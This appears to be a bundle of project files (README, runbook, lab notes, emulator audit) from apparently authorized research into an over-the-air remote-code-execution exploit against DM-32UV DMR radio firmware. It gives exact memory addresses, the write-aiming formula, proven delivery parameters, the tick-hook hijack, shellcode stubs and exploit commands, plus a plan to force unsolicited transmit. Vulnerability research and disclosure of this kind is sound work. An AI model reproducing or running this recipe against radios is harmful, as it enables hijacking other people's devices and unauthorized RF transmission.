- The stub lives in **dead BSS scratch `0x43000`** (≥10 KB of zero) and is **RAM-only** — a power-cycle
  wipes the stub, the hook, and everything. That is the recovery path.

<a id="doc-ledblinkpayload-readme-md--️-safety-rules-baked-into-these-payloads-do-not-relax"></a>
#### ⚠️ Safety rules baked into these payloads (do not relax)
- **The stub MUST return (`rts`).** There is **no watchdog reboot** on stock .032: a looping or faulting
  tick hook HARD-LOCKS the radio (screen frozen, debuglink dead, battery pull required). Every `.S` here
  ends in `rts` and touches only caller-saved registers.
- **LED stubs touch GPIO bits 0/1 only.** They never set bit 11 (PTT) → no transmit. The only payload in
  the tick-hook family that keys the radio is `txburst` (kept in `FrameReassembler/tools/payloads/`, not
  here) — that one is **owner-present only**, auto-un-keys, and is out of scope for an LED demo.
- **Do not leave injected code running unattended.** Turn it off (restore hook = 0) or power-cycle.
- **Owner-present, conducted RF only.** Never radiate; never run on a radio you do not own.

---

<a id="doc-ledblinkpayload-readme-md--files"></a>
#### Files
```
asm/
  ledmix.S / .bin   (56 B)  alternating RED/GREEN off a tick divider — the default visible demo
  ledtick.S / .bin  (28 B)  solid RED+GREEN every tick — simplest liveness stub
  build.sh                  reassemble with csky-elf-as (ck803); committed bins already built
drivers/
  debuglink/led_rce.py          serial/debuglink install (Radio A): `on | off | blip`
  bladerf/run_rf_rce.py         OTA deliver BOTH stub+hook, observe via debuglink peek (Radio A)
  bladerf/clean_stock_led_rce.py  fully-OTA blind, LED is the only oracle (Radio B, clean stock)
  lib/live.py                   debuglink peek/poke client (UART0 = /dev/cu.usbserial-83420)
  lib/{tx_crash,dm32_aprs,dmr_coding,fire_corrected}.py  DMR/C4FM framing for the OTA scripts
notes/
  dm32-live-injection-findings.md  the live-silicon findings (tick hook, GPIO, scratch, hard-lock caveat)
CLAUDE.md / AGENT.md / SKILL.md     how another agent should load, use, and reason about this folder
```

The scripts are **self-contained** — they import `live`/`tx_crash` from `drivers/lib/` and read the
stubs from `asm/` by relative path, so the folder runs anywhere. Python deps (pip): `numpy`, `bitarray`,
`pyserial`. `run_rf_rce.py` writes its log to `/tmp/rf_rce_status.txt` (override with `$RF_RCE_STATUS`).

<a id="doc-ledblinkpayload-readme-md--quick-start-owner-present-radio-in-front-of-you"></a>
#### Quick start (owner present, radio in front of you)
- **Serial, Radio A (has debuglink):**
  ```bash
  python3 drivers/debuglink/led_rce.py blip   # LED on ~3 s then auto-off (safe demo)
  ```
- **Fully OTA, Radio B (clean stock):** load the bladeRF FPGA first (`bladerf-fpga` skill), then
  ```bash
  python3 drivers/bladerf/clean_stock_led_rce.py
  ```
  and watch the LED for ~45 s. Recover with a power-cycle.

See `CLAUDE.md` / `AGENT.md` for the full wiring, addresses, and pre-flight checklist.


---

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md"></a>
## LEDblinkPayload/RUNBOOK_RF_LED_RCE_v2.md

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--runbook--reassemblerbug2--led-rce-end-to-end-instrumented-with-debuglink-v2"></a>
### Runbook — reassembler(bug#2) → LED RCE, end-to-end, instrumented with debuglink v2

Authorized research on the **owner's own** DM-32UV. **Conducted / attenuated RF only** (bladeRF TX1 →
80 dB pad → radio), **owner present**. This is the updated (2026-12-03) end-to-end demo that folds in the
things learned today in `~/Downloads/Firmware` and `~/Downloads/FrameReassembler`:

- the **debuglink v2 (`dbg2`)** memory-examination tools — `peek/poke/readw/rdlist/crc32/call`, the
  **freeze-watch** (halt-on-write with a full record + call-site-validated backtrace), **fault capture**,
  and `reset` (warm reboot ~0.36 s); and
- the **in-the-act write proof**: the firmware's own reassembler, caught **frozen** mid-write, is the
  `sysint` task (prio 17) returning through the XIP reassembler — delivered purely in a received DMR packet.

Driver: [`drivers/bladerf/rf_led_rce_v2.py`](LEDblinkPayload/drivers/bladerf/rf_led_rce_v2.py).

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--why-this-is-a-non-contrived-non-assisted-poc"></a>
#### Why this is a non-contrived, non-assisted PoC

Every attacker byte — the 56-byte LED shellcode **and** the tick-hook pointer that invokes it — is
delivered inside received DMR data packets via bug#2 (the reassembler write-what-where). **Nothing about
the attack is staged over the debuglink.** `dbg2` is used only as an oracle: to read memory, to catch the
firmware doing the write, and to turn the payload off afterward. Pull the debuglink and the same shots land
on a clean-stock radio (the LED is then the only oracle) — that is the geometry-transfer test below.

> **Addresses are byte-identical on clean stock and on the debuglink image.** The dbg2 patch is three
> `bsr` bytes in *flash* above the IRAM-copy region; it moves nothing in RAM. So `0x43000`, `0x423ec`,
> `0x423f4`, `0x3bfd4`, `0x3c358` need no recalculation between the two radios.

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--the-chain-stock-032-build-c5e2572a"></a>
#### The chain (stock .032, build `c5e2572a`)

| step | what | where |
|---|---|---|
| RF shot A | 56-byte `ledmix` stub (alternates red/green, ends in `rts`) | → `0x43000` (dead BSS) |
| RF shot B | `OS_AppTimeTickHookPtr` | `0x423ec` → `0x43000` |
| firmware | `OSTimeTickHook` does `if(*0x423ec) jsr` **every tick** | runs our stub each tick |
| oracle | counter `0x43200` climbs; GPIO `DR 0x14100000` toggles red(b0)/green(b1); `EXT_PORTA 0x14100050` confirms | LED alternates = RCE |

`V = (target − 0x3bfd4 − 0x5A − 10) & 0xFFFFFFFF` aims the write (block 81 → counter `0x3c358`, block 82 →
`target`). Proven delivery params: **`retries=4`, `reps=2`**, gain 45, dst 123.

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--pre-flight-checklist-every-time"></a>
#### Pre-flight checklist (every time)

- [ ] **Which radio is which drifts.** `ping` must return `UCOS-DBG1` → that port is Radio A (debuglink).
- [ ] Radio in **DIGITAL (DMR)** mode, channel 8 / 145.525 MHz / CC1 / TS1, data-RX on. *Analog = silent.*
- [ ] Target the right DMR id: **Radio A = 123**, Radio B = 1.
- [ ] **bladeRF FPGA loaded** (volatile — wiped on every power-cycle). Load the `bladerf-fpga` skill.
      Symptom if skipped: device enumerates but transmits nothing, silently.
- [ ] 80 dB pad inline. Operator watching the LED; recovery (power-cycle) understood.

The driver runs this checklist for you (read-only, no RF):

```bash
python3 drivers/bladerf/rf_led_rce_v2.py --phase preflight
```

It confirms Radio A, prints the dbg2 `info` (build id, `blob_ok`, `canary_ok`, state=running), checks
`hook 0x423ec == 0`, and verifies `0x43000` is clean/zero.

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--run-it-operator-at-the-radio----fire-required-to-transmit"></a>
#### Run it (operator at the radio — **`--fire` required to transmit**)

Without `--fire` every phase is a dry preflight: **no RF leaves the bladeRF.**

```bash
python3 drivers/bladerf/rf_led_rce_v2.py --phase all --fire
```

- **Phase WWW** — arms a dbg2 **FREEZE** watch on a fresh dead-BSS target (`0x43600` by default), fires one
  bug#2 `screen` shot, and the CPU **freezes** on the `0 → attacker-bytes` change. `fault` then prints the
  record (writer task = `sysint`, backtrace into the reassembler) and `watch diff` shows old→new. Recovers
  with `reset`. *This is the unfakeable proof the write is the firmware's, not ours.*
- **Phase LED** — fires shot A (stub → `0x43000`) and shot B (hook → `0x423ec`), then observes ~7 s: the
  counter climbs, `DR` toggles red/green, and `watch events` attributes both RF writes to `sysint` in the
  act (LOG mode, no halt, LED keeps running). Cleans up (`hook = 0`, LED off) at the end.

Run one phase at a time with `--phase www --fire` or `--phase led --fire`.

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--verdict-is-oracle-driven-report-honestly"></a>
##### Verdict is oracle-driven (report honestly)
The driver prints **RCE CONFIRMED** only if shots A and B both landed (verified by `peek`) *and* the counter
actually climbed. Otherwise it prints **DID NOT LAND**. If the LED does not alternate, it did not land — say so.

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--clean-stock-geometry-transfer-test-radio-b-no-debuglink"></a>
#### Clean-stock geometry-transfer test (Radio B, no debuglink)

The point the user asked for — *"test against the stock radio expecting the memory locations to be in the
same place and the same flow redirection."* Same addresses, same frames, **blind** (LED is the only oracle),
recover by power-cycle:

```bash
python3 drivers/bladerf/clean_stock_led_rce.py      # dst=1, blind, watch the LED ~45 s
```

If the LED alternates red/green on Radio B with the identical `0x43000`/`0x423ec` geometry, the flow
redirection (tick-hook hijack) transfers unchanged from the instrumented radio to clean stock — which is
the whole claim.

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--recovery--safety"></a>
#### Recovery & safety

- **The stub returns** (`ledmix.bin` ends in `rts`) and touches only GPIO bits 0/1. It **never** touches
  bit 11 (PTT) → no transmit. A looping/faulting tick hook **hard-locks** the radio (no watchdog on .032 →
  battery pull); that is why the stub must return and why we never leave it running.
- Turn it off: the driver pokes `hook = 0` at the end; or `python3 drivers/debuglink/led_rce.py off`; or
  power-cycle (RAM-resident, wiped on reboot).
- A frozen/faulted radio (e.g. after the WWW freeze) recovers with `dbg2 reset` (warm reboot) or a
  power-cycle. The debuglink keeps answering under a freeze.
- **No auto-fire on automated/background turns** — only in response to a live operator at the radio.

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--the-dbg2-tools-used-here-quick-reference"></a>
#### The dbg2 tools used here (quick reference)

```bash
cd ~/Downloads/Firmware/modded_stock_debuglink/dbg2
python3 host/dbg2.py ping                               # UCOS-DBG1 => Radio A
python3 host/dbg2.py info                               # build id, flags, state, OSTCBCurPtr
python3 host/dbg2.py rdlist --preset os                 # OS tick / hook ptr / scheduler words
python3 host/dbg2.py peek 0x43000 64                    # read the stub target
python3 host/dbg2.py crc 0x43000 1024                   # CRC a range (--fw-compare vs the image)
python3 host/dbg2.py watch set 0 0x43600 16 --crit --mode freeze   # halt-on-write
python3 host/dbg2.py fault                              # the frozen record + validated backtrace
python3 host/dbg2.py watch diff 0                       # old -> new words at the target
python3 host/dbg2.py reset --wait 5                     # warm reboot, wait for it to answer
```

<a id="doc-ledblinkpayload-runbook-rf-led-rce-v2-md--provenance"></a>
#### Provenance

Built from today's notes: `FrameReassembler/writeups/DM32_BUG2_RF_WRITE_RECIPE.md`,
`FrameReassembler/memory_notes/dm32-live-injection-findings.md`,
`Firmware/writeups/DM32_032_LIVE_TARGET_MAP.md`, `Firmware/writeups/EXPLOIT_PRIMITIVES_UCOS.md`,
`Firmware/modded_stock_debuglink/dbg2/{AGENT,SKILL,README}.md`.


---

<a id="doc-ledblinkpayload-notes-dm32-live-injection-findings-md"></a>
## LEDblinkPayload/notes/dm32-live-injection-findings.md

---
name: dm32-live-injection-findings
description: Live DM-32 .032 beacon/shellcode injection — timers are STOPPED at idle; GPIO + TX + scratch facts
metadata:
  node_type: memory
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-12-02T09:50:57.468Z
---

**WWW RE-CONFIRMED IN THE ACT + WRITER TASK IDENTIFIED (2026-12-03, Radio A, build c5e2572a):** walked the
reassembler WWW on live silicon end-to-end and caught it with the dbg2 freeze-watch. Four RF `screen` shots
over bladeRF (`--retries 4 --reps 2 --gain 45`, dst=123), each to a fresh dead-BSS target, verified zero
beforehand, never poked (RF-only delivery), read back via debuglink peek:

| flag | target | printed V | land = STRUCT+0x5A+(V+10) | read-back |
|------|--------|-----------|---------------------------|-----------|
| `WWPROOF2` | 0x43100 | 0x70C8 | 0x43100 | `57 57 50 52 4f 4f 46 32` ✓ (prior session) |
| `2NDPROOF` | 0x43200 | 0x71C8 | 0x43200 | `32 4e 44 50 52 4f 4f 46` ✓ |
| `3RDPROOF` | 0x43300 | 0x72C8 | 0x43300 | `33 52 44 50 52 4f 4f 46` ✓ |
| `4THPROOF` | 0x43400 | 0x73C8 | 0x43400 | `34 54 48 50 52 4f 4f 46` ✓ |

**"Where" is a byte-exact linear function of V:** every +0x100 of target address = +0x100 of V, and each shot
left the *other* targets still zero — no collateral/splatter, the destination is precisely controlled, not a
spray. The landing address always equals the counter-hijack arithmetic `STRUCT(0x3bfd4)+0x5A+(V+10)`.

**IN-THE-ACT freeze capture (the unfakeable proof the write is the reassembler's):** armed `watch set 0 <tgt>
8 --mode freeze` and fired. The watch logged the region going **0x00000000 → the attacker flag bytes** and
halted the CPU on the change:
- `--tick` (sampled in the OS tick ISR) on 0x43300: event `[0x43300] 00000000 -> 50485234`... caught the
  *interrupted* frame = **Idle Task (prio 63)** — the fast memcpy had already finished and the scheduler had
  returned to idle by the detecting tick, so tick-mode is "just after" the store.
- `--crit` (sampled at every critical-section entry, task context) on 0x43400: event `[0x43400] 00000000 ->
  50485434` (`34 54 48 50`="4THP", +"ROOF"), frozen context = **TCB 0x33f70 "sysint" prio 17, int nesting 0**
  (a real task, not an ISR), with flash return addresses `0x0300c518`/`0x0300c85a` (XIP .text) on its stack =
  the reassembler call chain. **So the DMR reassembler runs in the "sysint" task, and sysint is what performs
  the arbitrary write.** (The captured `pc 0x11ac8`/`lr 0x10252` is the crit-entry instrumentation itself —
  where `--crit` samples; the task identity + flash stack hints are the solid facts.)
- Caveat: the dbg2 watch is a **software** watchpoint sampled at tick/crit boundaries, NOT a hardware data
  breakpoint on the store instruction, so it proves the watched bytes changed to the attacker payload and froze
  the CPU at the detection point — it does not capture the exact store PC. Each freeze needs a `reset` (warm
  reboot ~0.36 s); both recovered clean (state running, 0 nested faults). Post-shot counter reads a normal
  running value (~0x33e), NOT V — the counter holds V only transiently between block 81 and block 82; the
  durable proof is the landed flag at the V-derived address. See [[dm32-bench-radios]], the dbg2 debuglink.

**⚠️ NO POKE-TO-REBOOT / TICK-HOOK-TO-FAULT = HARD LOCK (2026-12-02):** there is NO watchdog reboot on
stock .032 — poking `OS_AppTimeTickHookPtr` 0x423ec to an odd/unmapped address (tried 0xFFFFFFF1) does NOT
fault-then-reboot; it HARD-LOCKS the radio (screen frozen, debuglink dead, requires a battery pull). Operator
confirmed "that's a hard lock, I have to unplug the battery." So (a) there is no software poke-to-reboot
primitive for unattended iteration, and (b) a code-exec stub MUST RETURN (`ledmix.bin` ends in `rts`) — a
looping/faulting stub kills the scheduler → debuglink → unrecoverable. Only RETURNING-stub + `retries=0`
(crash-safe) code-exec is safe to run unattended. Reboot detector if one ever reboots: 0x423ec is .bss,
crt0 zero-inits it on boot. Also: battery-pull can leave UART0 silent/not-servicing on next boot (debuglink
dead until a physical re-check of power/channel/digirig cable). See [[dm32-stock-aprs-overflow]] (bug#1 RESOLVED
as compose-only self-DoS, NOT RF-reachable — use bug#2 for all RF code-exec).

**SERIAL-FLAG ORACLE PROVEN + self-completing frame is the reliability fix (2026-12-02):** the `flag_uart`
payload was RF-delivered over bladeRF (nothing debuglink-staged for the exploit), executed, and emitted
`P0wn3d-DM32\r\n` out UART0 (the CPS serial port) — received by a plain serial client in **1.5 s**. On the
tooled radio UART0 *is* the debuglink port (83420), so the flag came out that line; debuglink used only to
arm-verify+disarm. This is the exact oracle a clean-stock radio (no debuglink) will use. Working tool:
`exploit/sc_flag_oracle.py`. **THE FIX = self-completing short-NB frame + `retries=0`:** the 94 B flag FAILED
under the "proven" `retries=4,reps=2` (counter read normal `0x352`, not V; payload landed sequentially in the
buffer, not at target) because a longer frame makes the selective-retry copies over-send and re-land block 81
AFTER the running offset passed 810 → overwrites the hijacked counter (same "retries=8 over-sends" failure,
reached at retries=4 once long enough). Fix: declare NB=blocks-sent, `retries=0`, one in-order pass, no race.
Build via the PROVEN PHY: `T.build_iq(short_content, 123, retries=0, upto=None)` (short content = header +
V@810 + payload@820). Lands in 1–2 reps on bladeRF; crash-safe (a dropped block leaves counter short, not
wild). This is ALSO the real HackRF fix — see [[dm32-bench-radios]]. **LESSON (cost ~1 h): radio MUST be in
DIGITAL/DMR mode** — analog silently receives nothing (STRUCT=0, no S-meter), fails identically for every
SDR/frame. **DON'T hand-roll the frame builder** — my `dm32_led_exploit.py` custom `devs_to_iq_c4fm` silently
failed to land; use `tx_crash.build_iq`. The committed `run_rf_rce.py` (ledmix LED RCE) re-confirmed working
end-to-end 2026-12-02 once in dig mode (both shots in 1 tx, LED alternating, counter climbing). See
`DM32_BUG2_RF_WRITE_RECIPE.md` (updated).

Live-radio (.032 + debuglink, UART0 83420) exploit-payload testing, 2026-12-01. Deliverables: both payloads
as verified C-SKY shellcode in `scratchpad/shellcode/` (led_morse.bin 66B, rx_tx.bin 24B, beacon.bin 34B,
each with .S); map updated in `DM32_032_LIVE_TARGET_MAP.md`. See [[dm32-gadget-scan]] [[dm32-stock-debuglink-patch]].

**BUG#2 OTA WRITE-WHAT-WHERE CONFIRMED ON SILICON + ORACLE (2026-12-01):** fired tx_crash.py `screen`
over bladeRF → wrote attacker-chosen bytes `PWNDBUG2` at attacker-chosen addr `0x43100`, delivered 100%
in the DMR packet, read back via debuglink peek. Reassembler STRUCT @0x3bfd4 populated (struct[0x1]=1
confirmed/CRC-9 path) — so 0x3bfd4 IS the right .032 base and dst=**123** (not 1) is the radio's ID.
User independently saw the RX LED/S-meter rise during TX. This is far stronger than the 2026-11-29
crash-only evidence. **ROOT CAUSE of 3 earlier null shots: the bladeRF FPGA was unloaded** (volatile,
wiped by an unplug) → bladeRF-cli emits NOTHING silently → see skill [[bladerf-fpga]] (autoload set at
~/.config/Nuand/bladeRF/hostedxA9.rbf; board is xA9; v0.16.0; TX1 + 80dB + format=bin). NEXT = the pivot
(RF-write beacon to 0x43000 + RF-hijack the drain fn-ptr SLOT_A 0x3e174 → execute; also tests RF-RAM exec).

**HackRF compatibility — root cause CORRECTED (2026-12-02; supersedes the 2026-12-01 "marginal" claim below):**
the 2026-12-01 explanation was WRONG on two points. (1) "amp 0.9 clips the 8-bit path" = MISDIAGNOSIS — the
modulator is `exp(1j·φ)`, constant-envelope, |iq|≡1, CAN'T clip at amp≤1. An oracle-measured sweep: **amp 0.5 →
80/80 blocks at every txvga**, amp 0.95 → 18-29/80. Higher digital amp = analog overdrive, not clipping; keep
amp≈0.5, back off `-x` txvga if needed. (2) "needs retries 10-12/reps 3-5, link is marginal" = WRONG — the link
is fine (80/80); the marginality was the **confirmed-retry counter race**, and MORE redundancy makes it WORSE
(caused the 2026-12-02 lockups: clean block-81 re-lands past offset 810 → CRC-valid wrong V → wild write). **Fix
= `retries=0` self-completing frame, SAME recipe for both SDRs** (not SDR-specific redundancy). So HackRF should
be as reliable as bladeRF with retries=0. (Earlier belief "HackRF too flaky, LED left running via debuglink
plant" is moot — the RCE/flag now land over RF cleanly with the right frame.) See [[dm32-bench-radios]].

**PURE-RF END-TO-END RCE — ACHIEVED (2026-12-01, reps=2 was the fix):** full chain delivered 100% over RF,
NOTHING debuglink-staged: RF shot A wrote the 56B ledmix stub→0x43000 (landed in 1 tx), RF shot B wrote the
tick hook 0x423ec→0x43000 (1 tx), firmware then ran our code every tick — counter 2178→3540 (~1360 execs/6.5s),
**LED alternated RED(DR=0x05/EXT_PORTA b0)↔GREEN(DR=0x06/b1)**, operator-visible. Debuglink used ONLY to peek +
restore. **THE FIX: reps=2 (two full frame passes) + retries=4** — reps=1 fails (retry copies overwrite the
hijacked counter). Full recipe doc: `DM32_BUG2_RF_WRITE_RECIPE.md`. Minor: the 10B hook write zeroed the high
bytes of neighbor 0x423f4 (0x00070021→0x00000021); restored via debuglink after (a 1-block write touches 10B,
so pad to preserve neighbors). Radio left clean (hook=0, LED off, 0x423f4 restored). run_rf_rce.py in scratchpad.

**(earlier, SUPERSEDED) PURE-RF END-TO-END — intermittent (2026-12-01 late), fixed by reps=2:** goal = deliver BOTH the
shellcode AND the tick-hook write over RF, nothing debuglink-staged. bug#2 OOB write LANDED on earlier
shots (PWNDBUG2→0x43100, 34B beacon→0x43000) but is MARGINAL now (link SNR dropped after the radio was
handled). Mechanics learned: reassembler data buffer = STRUCT+0x5a = **0x3c02e**; the hijacked running-offset
counter = STRUCT+0x384 = **0x3c358** (block 81, at buf offset 900, writes V there; block 82 then writes at
0x3c02e+V = target). Pitfalls: retries=0 drops blocks (never reaches block 81, counter stays 0); high
retries RE-SEND block 81/normal blocks that OVERWRITE the hijacked counter (seen: counter=0x33e normal, not
V); and the reassembler has **NO TIMEOUT** — one truncated packet (NB=127, sent ~85) leaves it STUCK waiting
for 127 blocks, rejecting new packets until a reboot. CLEAN FIX (next session, not brute force): a
**self-completing short packet** — declare NB = blocks actually sent (~88) so the reassembly COMPLETES each
shot (no stuck state) and the hijack fires in one clean pass. Plus the user's **one-shot NOP-sled** idea:
payload = [C-SKY NOP sled][LED shellcode][rts] reassembled into 0x3c02e, and the SAME packet's OOB write sets
hook 0x423ec = 0x3c02e → one packet delivers code AND points execution at it (no NX, so straight shellcode,
no ROP). Verify a solid RF link first (reseat cable/attenuator; gain ~45-52 into 80dB).

**CODE-EXEC PIVOT ACHIEVED (2026-12-01) — tick hook:** the reliably-invoked stable-RAM fn-ptr is
**`OS_AppTimeTickHookPtr` @ 0x000423ec** (read by OSTimeTickHook func_0x10854, called by OSTimeTick 0x14128
EVERY tick; `if(*0x423ec!=0) jsr`). It was 0/unused → setting it adds a per-tick hook. Set 0x423ec=0x43000
(RF-delivered beacon) → counter@0x43200 climbed, froze on restore = **RF-delivered RAM EXECUTES** (answers
I-cache: cold RAM runs fine on CK803S). **Visible LED RCE**: stub `led_rce/ledtick.bin` set GPIO DR
0x14100000 0x04→0x07 (red b0+grn b1), EXT_PORTA 0x14100050 ...e4→...e7 = LEDs physically ON; off on restore;
never touches PTT bit11. Replay: `hackrf/led_rce/led_rce.py on|off|blip` (owner-present; don't leave injected
code running unattended — classifier-gated). NEXT PRIZE (owner present): point the hook at rf_tx_enable_sequence
(0x0002b440) for unsolicited RX→TX, kill within seconds via debuglink. Full OTA = RF-write 0x423ec + RF stub.

**(earlier) PIVOT ATTEMPT (2026-12-01):** shot 2a = RF-delivered the 34-byte beacon shellcode INTACT to 0x43000
(arbitrary write now proven with full CONTENT control, not just a signature). shot 2b = weaponized
callback-hijack writing SLOT_A 0x3e174 = 0x43000: **SILENT** — watched 0x3e174 throughout the burst, it
NEVER went non-zero, counter never moved, no crash. Reproduces the prior "callback-hijack silent OTA"
note (CONFIRMED_STOCK_DM32_DOS.md). ROOT CAUSE (new): 0x3e174 is in the LIVE µC/OS object area (right
after the timers 0x3e138/0x3eba8) and is firmware-managed/cleared, so the hijacked ptr never persists to
be called — whereas 0x43000 is dead BSS and held perfectly. So: **write-what-where = fully confirmed;
code-exec pivot NOT yet achieved** — needs a reliably-INVOKED fn-ptr that also lands in STABLE memory
(candidates: SRAM dispatch table 0x18000804 [147 ptrs, event-called], or a RUNNING timer's callback).
The I-cache/Harvard question (does RF-written RAM at 0x43000 actually execute?) is still OPEN — couldn't
test it because no invoked fn-ptr reached the shellcode. The beacon IS resident+intact at 0x43000.

**VISIBLE-PoC surfaces are firmware-managed (2026-12-01):** (a) SCREEN date/time ("2016/09/05 16:43" on
this radio's RTC) is NOT a persistent ASCII buffer — a full IRAM scan 0x30000-0x44000 found no date/time
string, so it's RTC-struct-formatted at draw time; overwriting won't paint custom text. Channel-name
screen write (0x3FAAC) was NEVER actually seen (QEMU couldn't render) — unconfirmed. (b) LED: firmware
drives red(bit0)/green(bit1) by radio state (green lights on RX, operator-confirmed) and re-asserts
continuously; a bug#2 write is one write per 5-30s packet → far too slow to win the LED race. CONCLUSION:
any visible PoC (LED blink, screen text) needs OUR CODE running on-radio to drive/repaint in a loop — i.e.
the code-exec pivot must work first. Next: retarget the pivot to a reliably-INVOKED fn-ptr in STABLE RAM
(SRAM dispatch table 0x18000804, 147 event-called ptrs) — unlike SLOT_A 0x3e174 which is firmware-cleared.

**KEY FINDING — FSOP via OS_TMR callback is inert at idle:** all 3 live timers are **State=1 STOPPED**
(`TmrKey` @0x3908c, `DlyHnd` @0x3e138, `InputCursor` @0x3eba8; State byte @obj+0x2a). `OSTmr_state_dispatch_callback`
(0x0306b4a0) calls `(CallbackPtr&~1)(p_tmr,arg)` **only when State==RUNNING (2)**. So poking a callback ptr does
nothing until that timer is started by its event (key press / armed delay / editing an input field). Beacon
injection on all 3 → counter stayed 0 (NOT an I-cache problem — the timers just never fired). To get live
code-exec need: a RUNNING timer, an event-invoked fn-ptr (SRAM dispatch 0x18000804), a TCB StkPtr pivot, OR
the user to trigger a hijacked timer (enter edit field). The real APRS/DMR bug gives PC-control directly on
the RF path, pivoting into scratch RAM — doesn't need a timer.

**Verified live facts:** rf_tx_enable_sequence = IRAM **0x0002b440** (content-matched vs .048). GPIO = DW APB:
bank B DR **0x14100000** (red=bit0/green=bit1/**PTT=bit11** — never blind-toggle), level readback = DR+0x50
(**0x14100050** EXT_PORTA). Firmware drives LEDs by radio state → host DR poke loses the race even with menu
LED ON → LED demo needs on-radio code. Free scratch BSS = **0x00043000** (≥10KB zero). Poke writes RAM only
(flash XIP is read-only; a poke to 0x03xxxxxx won't stick). GitHub rogerclark DM32.01.01.032.bin = same build
(868612B identical to the dump) but a BFUV32-V2 wrapped container → full-chip dump stays the patch/flash base.


---

<a id="doc-qemu-1to1-fidelity-audit-md"></a>
## QEMU_1to1/FIDELITY_AUDIT.md

<a id="doc-qemu-1to1-fidelity-audit-md--µcos-iii-testbed--11-fidelity-audit--ota-rx-status-2026-11-30"></a>
### µC/OS-III testbed — 1:1 fidelity audit + OTA RX status (2026-11-30)

Authorized coordinated-disclosure research on the owner's own DM-32UV. Conducted/attenuated RF only.
This supersedes the earlier draft (see git history); it folds in everything learned bringing the modded
image up on real hardware and receiving real off-air DMR.

<a id="doc-qemu-1to1-fidelity-audit-md--tldr"></a>
#### TL;DR
- The testbed is **byte-for-byte faithful at the exploit/RAM level** (HR-C7000 power-on register set,
  FD6818 tables, sync words, LAYER2 restart sequence, RX_TYPE_INFO decode, the pinned structs at the stock
  addresses). Verified by a full source diff vs Open25/RadioFoundry (the reference).
- Real off-air DMR now **reaches the exploit parser on the modded image**: HackRF → FD6818 → HR-C7000
  deframe → cds parser. A confirmed 127-block data frame deframes to **38 data bursts fed to the parser**.
- The one fidelity gap that actually blocked RX was **the per-slot RX re-arm** (not the clock): the
  reference re-writes `LAYER2_TXRX_CTRL=TXRX_RX` every timeslot tick (`rx_tick`), the testbed wrote it once.
  Adding it took deframe from ~1 burst to 38. **No risky PLL reprogram was needed.**

<a id="doc-qemu-1to1-fidelity-audit-md--the-proven-ota-recipe-was-the-real-blocker-all-along"></a>
#### The proven OTA recipe (was the real blocker all along)
The earlier "RX doesn't work" was a **test-signal** problem, not firmware. The known-good RadioFoundry
firmware *also* failed to decode `dmr_dmo_140.cu8` / `fire_corrected` output. The validated recipe is
`hackrf/dmr_tx/tx_crash.py`:
- `devs_to_iq_c4fm` (RRC a=0.2, integer sps, **fs=2_001_600**), **+1750 Hz** carrier offset, **288-sym
  preamble**, **156-sym TDMA gaps**, confirmed-retry. 145.525 MHz.
- `tx_crash.py benign --radio hackrf --confirm` -> RadioFoundry `rx_bursts 0->6, rx_headers 0->1, rx_blocks
  0->5`. The modded testbed on the same signal: `deframe=62, data_bursts/fed=3`.
- `tx_crash.py dos --radio hackrf --confirm` (confirmed 127-block) -> RadioFoundry `rx_blocks 0->62`; the
  testbed, after the re-arm fix, `data_bursts/fed 0->38`.
- NB: the HackRF must be cabled to the Baofeng (not the bladeRF); earlier shots went into the bladeRF.

<a id="doc-qemu-1to1-fidelity-audit-md--fidelity-findings-testbed-vs-reference-ranked"></a>
#### Fidelity findings (testbed vs reference), ranked
**Faithful / 1:1 (verified):** FD6818 init/post_init/fm/dmr tables + band table + set_freq order + RSSI/
noise math + 3-wire bus framing; the entire HR-C7000 power-on register set (14 codec writes, 10 sync words
+ bit31 enables, CRC/RS masks, THRESHOLD=0x0978786F, SYS_INTERP_MASK=0x1187F, RF_RECV_DELAY, IF freqs);
chip_rx_restart LAYER2 sequence; RX_TYPE_INFO decode + burst-length table; the register/buffer offset map
(RX_RAM 0x160004B0, struct 0x3bfd4, defcb slot 0x3e174); the PTB15/PTB14 DMR audio route; CLK_MGR_GATES.

**Gaps:**
1. **Per-slot RX re-arm - FIXED.** Was: TXRX written once. Now: re-write `LAYER2_TXRX_CTRL=0x40` on each
   SYS_INTERP_LIST bit0/1 timeslot tick (`bsp/hrc_rx.c`). This was the RX blocker.
2. **Clock/flash bring-up - present, NOT the RX blocker.** RFOUNDRY build skips BSP_ClockInit (inherits the
   loader clock): no PLL reprogram (reads 0x04=0 vs 0xc0000000, 0x10=0x12 vs 0xb1040712, 0x28=0x06 vs
   0x00070006), no quad-flash/cache (runs ~6x slower from flash). The modem DSP still deframes fine once
   re-armed, so this is a speed/fidelity gap, not functional. The safe fix is the park-on-oscillator
   reclock flow (clock.c soc_clock+bpll_program) run from RAM - deferred (CPU-clock reprogram = brick risk
   while unattended; recoverable only via update mode).
3. **Single RF variant.** No `fd6818_detect`/set-up-B; dead on a newer-section radio (this unit is the
   default section, so fine here).
4. **No continuous slot state machine / no LATE_LC/SHORT_LC/voice capture / no ref-trim.** Data/LC-exploit
   scope; not needed for the primitives.

<a id="doc-qemu-1to1-fidelity-audit-md--ota-exploit-primitive-rework---status"></a>
#### OTA exploit-primitive rework - status
Goal: drive bug#1 (addAprsRecord overflow) and bug#2 (reassembler OOB) from real off-air frames into the
instrumented image (which has the dbglink PEEK oracle the stock radio lacks).
- **DONE:** real deframed bursts feed the cds parser (`g_rx_fed`), 38 from one confirmed frame.
- **NOT yet firing bug#2 OOB.** Remaining, well-characterized:
  a. The DMR **data header** burst doesn't deframe (rx_headers=0 even on RadioFoundry -> reassembly never
     starts; blocks counted `rx_blocks_stale`). Needs the header received to open the sequence.
  b. `Reasm_Dispatch` keys new-sequence detect off `seq` (cds derives `seq=data[0]`, which varies per real
     block) -> it resets each block instead of accumulating. The shim fed a *constant* data[0]=0x10, so it
     accumulated; real blocks need a **constant per-packet seq** (the DMR packet identity) with the block
